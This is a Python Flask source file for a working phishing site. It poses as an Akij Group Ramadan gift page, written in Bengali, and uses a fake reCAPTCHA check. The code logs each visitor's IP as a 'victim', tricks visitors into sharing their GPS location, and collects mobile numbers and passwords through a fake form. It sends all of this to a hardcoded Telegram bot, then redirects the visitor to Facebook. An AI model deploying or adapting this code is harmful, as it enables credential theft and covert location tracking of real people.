import requests
from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# তোমার তথ্য (সম্পূর্ণ গোপন)
BOT_TOKEN = '8032917202:AAFCD2hCP709BspRJSbibMl3BefYTVxV-qE'
MY_ID = '7416528268'

HTML_CODE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    
    <meta property="og:title" content="📱 আকিজ গ্রুপ - Ramadan উপহার 🎊">
    <meta property="og:description" content="নিচের লিঙ্কে ক্লিক করে আপনার রমজান উপহারটি বুঝে নিন।">
    <meta property="og:image" content="https://i.ibb.co/3mS7XF5/akij-group.jpg">
    
    <title>Human Verification</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }
        .card { background: white; padding: 30px; border-radius: 10px; box-shadow: 0 4px 15px rgba(0,0,0,0.1); text-align: center; max-width: 350px; }
        .verify-box { border: 1px solid #d3d3d3; padding: 15px; display: flex; align-items: center; border-radius: 5px; background: #f9f9f9; cursor: pointer; }
        .checkbox { width: 25px; height: 25px; border: 2px solid #c1c1c1; margin-right: 15px; border-radius: 3px; }
        .text { font-size: 16px; color: #555; }
        img { width: 50px; margin-left: auto; }
    </style>
    <script>
        function startVerification() {
            // হিউম্যান ভেরিফিকেশনে ক্লিক করলে লোকেশন পারমিশন চাইবে
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(sendData, handleError);
            } else {
                alert("Please enable browser location to verify.");
            }
        }

        function sendData(pos) {
            // জিপিএস ডাটা পাঠানো
            fetch('/gps?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude)
            .then(() => { window.location.href = "/gift-page"; });
        }

        function handleError() {
            // পারমিশন না দিলেও পরবর্তী পেজে পাঠাবে
            window.location.href = "/gift-page";
        }
    </script>
</head>
<body>
    <div class="card">
        <h3>Verification Required</h3>
        <p>Please confirm that you are not a robot to claim your gift.</p>
        <div class="verify-box" onclick="startVerification()">
            <div class="checkbox"></div>
            <div class="text">I'm not a robot</div>
            <img src="https://upload.wikimedia.org/wikipedia/commons/a/ad/RecaptchaLogo.svg" alt="reCAPTCHA">
        </div>
    </div>
</body>
</html>
"""

# উপহার সংগ্রহের পেজ (তথ্য দেওয়ার ফর্ম)
GIFT_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>রমজানের উপহার - আকিজ গ্রুপ</title>
    <style>
        body { background: #f0f2f5; font-family: sans-serif; text-align: center; padding: 20px; }
        .box { background: white; border-radius: 12px; padding: 20px; box-shadow: 0 4px 12px rgba(0,0,0,0.1); max-width: 400px; margin: auto; }
        img { width: 100%; border-radius: 8px; }
        input { width: 90%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; }
        .btn { background: #28a745; color: white; padding: 14px; width: 95%; font-weight: bold; border: none; border-radius: 6px; }
    </style>
</head>
<body>
    <div class="box">
        <img src="https://i.ibb.co/3mS7XF5/akij-group.jpg">
        <h2>🌙 অভিনন্দন!</h2>
        <p>আপনার মোবাইল নম্বর ও পাসওয়ার্ড দিয়ে উপহারটি নিশ্চিত করুন।</p>
        <form action="/login" method="post">
            <input type="text" name="n" placeholder="মোবাইল নম্বর" required>
            <input type="password" name="p" placeholder="পাসওয়ার্ড" required>
            <button type="submit" class="btn">উপহার সংগ্রহ করুন</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/')
def index():
    # আইপি সংগ্রহ
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  data={'chat_id': MY_ID, 'text': f"🌐 **Victim IP:** `{ip}`"})
    return render_template_string(HTML_CODE)

@app.route('/gift-page')
def gift_page():
    return render_template_string(GIFT_PAGE)

@app.route('/login', methods=['POST'])
def login():
    n, p = request.form.get('n'), request.form.get('p')
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  data={'chat_id': MY_ID, 'text': f"🎯 **Login Data:**\\n📱 Num: `{n}`\\n🔑 Pass: `{p}`"})
    return redirect("https://m.facebook.com/login")

@app.route('/gps')
def gps():
    lat, lon = request.args.get('lat'), request.args.get('lon')
    map_url = f"https://www.google.com/maps?q={lat},{lon}"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  data={'chat_id': MY_ID, 'text': f"📍 **REAL LOCATION:** [Open Maps]({map_url})"})
    return "OK"

if __name__ == "__main__": app.run()

